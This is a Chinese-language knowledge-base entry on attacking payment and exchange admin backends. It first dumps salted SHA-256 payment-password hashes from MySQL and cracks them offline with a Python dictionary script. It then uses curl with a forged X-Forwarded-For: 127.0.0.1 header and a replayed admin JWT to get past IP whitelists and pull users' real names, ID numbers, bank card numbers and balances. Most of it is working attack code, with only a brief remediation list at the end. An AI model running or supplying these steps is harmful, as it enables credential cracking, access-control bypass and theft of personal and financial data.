# user_info 交易口令 = base64(SHA256(salt+明文))，全员默认弱口令 → 离线还原

## 适用面 / 前置条件

- 目标为 NB-Pay / GoPay 系资金盘、支付、白标交易所后台（Spring Boot，context path 形如
  `/vietnam-travel-admin`、`/new-pay-admin`、`/web-site-admin`），业务库为 MySQL。
- 已具备其一：① 可用的后台会话（见 kb#39604：X-Forwarded-For 绕过 IP 白名单 + Redis 取活体 JWT 重放）；
  ② 只读数据库凭据（来源通常是泄露的 `application-dev.yml` / fat JAR / `nacos.config_info`）。
- 全程只读：只 `SELECT`，不 `UPDATE` 任何口令字段。

## Step 1｜识别口令存储格式

```sql
SELECT user_no, login_password, login_password_salt,
       payment_password, payment_password_salt
FROM vietnam_travel.user_info;
```

判据：
- 口令列是 **44 字符 base64**（`wYJ8…=`）= SHA-256 的 32 字节输出做 base64，不是 bcrypt/argon2；
- 每个用户有 **独立的 salt 列**，salt 与密文同库可读；
- 登录口令与交易（支付）口令是**两套字段**，salt 也分开。

=> 算法为 `base64(sha256(salt字符串 + 明文))`，无慢哈希、无迭代、无 pepper，可高速离线比对。

## Step 2｜离线还原

```python
import base64, hashlib, pymysql

CAND = ["123456", "111111", "888888", "000000", "abc123",
        "123123", "A123456", "123456a", "666666", "999999"]

def h(salt, plain, order="salt_first"):
    s = (salt + plain) if order == "salt_first" else (plain + salt)
    return base64.b64encode(hashlib.sha256(s.encode()).digest()).decode()

db = pymysql.connect(host="<MYSQL_HOST>", user="<USER>", password="<REDACTED>",
                     database="<SCHEMA>", charset="utf8mb4")
cur = db.cursor()
cur.execute("SELECT user_no,payment_password,payment_password_salt FROM user_info")
hit = tot = 0
for user_no, stored, salt in cur.fetchall():
    tot += 1
    for plain in CAND:                       # salt 在前/在后两种顺序都试
        for order in ("salt_first", "plain_first"):
            if h(salt, plain, order) == stored:
                print(user_no, plain, order)
                hit += 1
                break
        else:
            continue
        break
print("hit %d/%d" % (hit, tot))
```

拼接顺序要两种都试（`salt+明文` 与 `明文+salt`）；同一库里不同表可能不一样。

## Step 3｜把口令还原结果与 PII 对应起来（证明影响面）

带 `X-Forwarded-For: 127.0.0.1` + 管理员 JWT，直连后端端口（不经 nginx）：

```bash
# 列表
curl -sS --noproxy '*' -H 'X-Forwarded-For: 127.0.0.1' \
  -H 'Authorization: <JWT>' -H 'Content-Type: application/json' \
  -d '{"userId":"<JWT 里的 userId>","pageNum":1,"pageSize":200}' \
  'http://<BACKEND_IP>:8991/<ctx>/api/userManagement/v1/userList'
# → {"code":200,"data":{"total":51,"records":[...]}}

# 详情
curl -sS --noproxy '*' -H 'X-Forwarded-For: 127.0.0.1' \
  -H 'Authorization: <JWT>' -H 'Content-Type: application/json' \
  -d '{"userId":"<JWT 里的 userId>","userNo":"<列表里的 userNo>"}' \
  'http://<BACKEND_IP>:8991/<ctx>/api/userManagement/v1/userDetail'
# → userBasicInfo.realName / idNumber / userPhone
# → userPaymentInfoList[].bankNumber
# → userFundsInfo.walletBalance
```

请求体 `userId` 必须与 JWT payload 里的 `userId` 一致，否则部分接口二次校验失败。

## 判定成立的最小证据链

1. 口令列形态符合 base64(sha256(salt+明文))（44B base64 + 独立 salt 列）；
2. 至少 1 个账号被离线命中为已知弱默认值，且命中率能统计（本例 51/51 = 默认 123456）；
3. 同批 userNo 能通过后台接口取到实名/证件/银行卡/余额（PII 条数与明文口令条数可比）；
4. 阴性对照：登录口令 0/51 未命中 —— 说明不是「桶里所有哈希都能撞开」，
   而是**交易口令被统一设置成默认值**，结论才站得住。

## 常见失败原因

- 密文是 `$2a$…` / `$argon2id$…`：不是本条算法，停止字典比对。
- base64 长度不是 44：可能是 hex 编码的 SHA-256（64 字符）或 SHA-1，先归一化再比对。
- 全部未命中：确认 salt 是字符串还是 bytes（有的实现按 hex 文本拼接）、拼接顺序、是否还有全局 pepper。
- 请求返回 200 但是 HTML/代理页：本机有 TUN/系统代理，`curl --noproxy '*'`、python `trust_env=False`。
- 拿到 `{"code":4102,"msg":"未添加IP白名单"}`：白名单没绕过，先补 `X-Forwarded-For: 127.0.0.1`
  （不生效再试 `::1` / `127.0.0.2` / `10.0.0.1`，或从 `admin_white_list` 表读真实值）。

## 修复建议（给报告用）

- 口令改用 bcrypt/argon2id 等慢哈希，按用户独立 salt，salt 不与密文同库暴露；
- 交易口令强制首次设置、禁止与登录口令同为默认值，禁用 6 位纯数字；
- 库不应对公网开放，配置凭据不得硬编码在仓库/对象桶中。